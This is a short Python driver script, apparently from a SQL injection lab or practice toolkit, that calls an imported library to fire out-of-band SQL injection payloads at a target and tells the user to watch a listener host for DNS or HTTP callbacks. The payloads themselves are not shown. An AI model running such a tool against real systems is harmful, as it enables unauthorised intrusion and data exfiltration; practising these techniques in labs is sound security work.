#!/usr/bin/env python3
from lib.sqli import oob


def main() -> None:
    args = oob.arg_parser().parse_args()
    fired = oob.solve(args, lambda d: d.oob(args.listener))
    print("fired OOB payload for:", ", ".join(fired) or "(none)")
    print(f"check {args.listener} for a DNS/HTTP interaction")


if __name__ == "__main__":
    main()
